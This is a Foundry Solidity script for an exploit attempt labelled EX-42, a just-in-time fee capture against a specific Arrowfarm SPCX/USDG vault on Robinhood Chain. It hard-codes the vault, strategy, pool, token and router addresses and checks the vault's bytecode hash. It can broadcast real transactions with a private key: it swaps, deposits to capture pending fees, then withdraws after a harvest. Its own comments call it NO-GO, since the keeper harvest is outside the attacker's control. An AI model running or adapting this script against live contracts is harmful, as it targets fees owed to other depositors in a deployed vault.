// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import "forge-std/Script.sol";
import "forge-std/console2.sol";

interface IERC20A {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
    function decimals() external view returns (uint8);
}

interface IVaultA {
    function previewDeposit(uint256, uint256) external view returns (uint256, uint256, uint256, uint256, uint256);
    function deposit(uint256, uint256, uint256) external;
    function withdrawAll(uint256, uint256) external;
    function balanceOf(address) external view returns (uint256);
    function totalSupply() external view returns (uint256);
    function balances() external view returns (uint256, uint256);
    function depositFee() external view returns (uint256);
    function strategy() external view returns (address);
}

interface IStrategyA {
    function fees0() external view returns (uint256);
    function fees1() external view returns (uint256);
    function lastHarvest() external view returns (uint256);
    function lockedProfit() external view returns (uint256, uint256);
    function isCalm() external view returns (bool);
    function maxTickDeviation() external view returns (int56);
}

interface IRouterA {
    struct ExactInputSingleParams {
        address tokenIn;
        address tokenOut;
        uint24 fee;
        address recipient;
        uint256 amountIn;
        uint256 amountOutMinimum;
        uint160 sqrtPriceLimitX96;
    }
    function exactInputSingle(ExactInputSingleParams calldata params) external payable returns (uint256 amountOut);
}

/// @notice Guarded two-stage script for EX-42 (Arrowfarm spcx-usdg JIT fee capture, Robinhood Chain 4663).
/// STAGE=deposit (default): swap USDG -> SPCX via Uniswap V3 SwapRouter02, approve vault, deposit.
/// STAGE=exit: withdrawAll from vault, swap SPCX -> USDG via SwapRouter02 (only after keeper harvest + 1h).
/// The keeper harvest itself is NOT callable by the attacker and is NOT included here; that is the NO-GO blocker.
contract ArrowfarmJit is Script {
    uint256 internal constant EXPECTED_CHAIN_ID = 4663;
    address internal constant VAULT = 0x71B146Ab3824683e0e928d114CCe9CF95BF6CD5f;
    address internal constant STRAT = 0x0D86129112Bc7F6193240b668B527Fa520119530;
    address internal constant POOL = 0xc61284332117c3FB23A2A56cceFFD07F7aF60029;
    address internal constant SPCX = 0x4a0E65A3EcceC6dBe60AE065F2e7bb85Fae35eEa;
    address internal constant USDG = 0x5fc5360D0400a0Fd4f2af552ADD042D716F1d168;
    address internal constant ROUTER = 0xCaf681a66D020601342297493863E78C959E5cb2;
    address internal constant USDG_WHALE = 0xBeEff033F34C046626B8D0A041844C5d1A5409dd;
    bytes32 internal constant EXPECTED_VAULT_CODEHASH =
        0x490705fe2af134526d2a08f804c534e11eff8ac2ea4f48aa0e7defb339e462fd;

    function run() external {
        require(block.chainid == EXPECTED_CHAIN_ID, "wrong chain id (need Robinhood Chain 4663)");
        require(VAULT.codehash == EXPECTED_VAULT_CODEHASH, "vault bytecode changed");
        require(IVaultA(VAULT).strategy() == STRAT, "vault strategy changed");
        require(IVaultA(VAULT).depositFee() == 20, "depositFee changed");
        require(ROUTER.code.length > 0, "SwapRouter02 missing");

        uint256 f0 = IStrategyA(STRAT).fees0();
        uint256 f1 = IStrategyA(STRAT).fees1();
        uint256 lh = IStrategyA(STRAT).lastHarvest();
        console2.log("chainid", block.chainid);
        console2.log("vault", VAULT);
        console2.log("strategy", STRAT);
        console2.log("pending_fees0_SPCX", f0);
        console2.log("pending_fees1_USDG", f1);
        console2.log("lastHarvest", lh);
        console2.log("isCalm", IStrategyA(STRAT).isCalm());

        string memory stage = vm.envOr("STAGE", string("deposit"));
        bool isDeposit = keccak256(bytes(stage)) == keccak256(bytes("deposit"));
        bool isExit = keccak256(bytes(stage)) == keccak256(bytes("exit"));
        require(isDeposit || isExit, "STAGE must be deposit or exit");

        uint256 pk = vm.envOr("PRIVATE_KEY", uint256(0));
        address sender = pk != 0 ? vm.addr(pk) : vm.envAddress("SENDER");
        uint256 usdgAmount = vm.envOr("USDG_AMOUNT", uint256(350e6));

        if (pk == 0) {
            // Local dry-run only: fund the simulated sender and prank as them.
            // These cheatcodes are never used in broadcast mode (pk != 0).
            vm.deal(sender, 10 ether);
            if (isDeposit) {
                require(IERC20A(USDG).balanceOf(USDG_WHALE) >= usdgAmount, "USDG whale lacks funds");
                vm.prank(USDG_WHALE);
                IERC20A(USDG).transfer(sender, usdgAmount);
            } else {
                require(
                    IVaultA(VAULT).balanceOf(sender) > 0,
                    "dry-run STAGE=exit requires SENDER with vault shares; use forge test for full simulated cycle"
                );
            }
            vm.startPrank(sender);
        } else {
            vm.startBroadcast(pk);
        }

        if (isDeposit) {
            require(IERC20A(USDG).balanceOf(sender) >= usdgAmount, "insufficient USDG balance");
            IERC20A(USDG).approve(ROUTER, 0);
            IERC20A(USDG).approve(ROUTER, usdgAmount);
            uint256 minSpcx = vm.envOr("MIN_SPCX_OUT", uint256(0));
            uint256 spcxOut = IRouterA(ROUTER).exactInputSingle(
                IRouterA.ExactInputSingleParams({
                    tokenIn: USDG,
                    tokenOut: SPCX,
                    fee: 500,
                    recipient: sender,
                    amountIn: usdgAmount,
                    amountOutMinimum: minSpcx,
                    sqrtPriceLimitX96: 0
                })
            );
            console2.log("USDG_in", usdgAmount);
            console2.log("SPCX_out", spcxOut);
            uint256 spcxBal = IERC20A(SPCX).balanceOf(sender);
            require(spcxBal > 0, "no SPCX received");
            IERC20A(SPCX).approve(VAULT, 0);
            IERC20A(SPCX).approve(VAULT, type(uint256).max);
            (uint256 sh, uint256 a0, uint256 a1, uint256 pf0, uint256 pf1) =
                IVaultA(VAULT).previewDeposit(spcxBal, 0);
            console2.log("preview_shares", sh);
            console2.log("preview_amount0", a0);
            console2.log("preview_amount1", a1);
            console2.log("preview_fee0", pf0);
            console2.log("preview_fee1", pf1);
            IVaultA(VAULT).deposit(a0, a1, 0);
            console2.log("shares_after_deposit", IVaultA(VAULT).balanceOf(sender));
            console2.log("NO-GO: keeper must call harvest before profit exists; attacker cannot trigger it.");
        } else {
            (uint256 lp0, uint256 lp1) = IStrategyA(STRAT).lockedProfit();
            console2.log("lockedProfit0_before_withdraw", lp0);
            console2.log("lockedProfit1_before_withdraw", lp1);
            uint256 shares = IVaultA(VAULT).balanceOf(sender);
            require(shares > 0, "no vault shares to withdraw");
            IVaultA(VAULT).withdrawAll(0, 0);
            uint256 spcxBal = IERC20A(SPCX).balanceOf(sender);
            console2.log("SPCX_after_withdraw", spcxBal);
            require(spcxBal > 0, "no SPCX received from withdraw");
            IERC20A(SPCX).approve(ROUTER, 0);
            IERC20A(SPCX).approve(ROUTER, spcxBal);
            uint256 minUsdg = vm.envOr("MIN_USDG_OUT", uint256(0));
            uint256 usdgOut = IRouterA(ROUTER).exactInputSingle(
                IRouterA.ExactInputSingleParams({
                    tokenIn: SPCX,
                    tokenOut: USDG,
                    fee: 500,
                    recipient: sender,
                    amountIn: spcxBal,
                    amountOutMinimum: minUsdg,
                    sqrtPriceLimitX96: 0
                })
            );
            console2.log("USDG_out", usdgOut);
            console2.log("USDG_final_balance", IERC20A(USDG).balanceOf(sender));
            console2.log("NO-GO: exit succeeds only after external keeper harvest + 1h unlock.");
        }
        if (pk == 0) {
            vm.stopPrank();
        } else {
            vm.stopBroadcast();
        }
    }
}
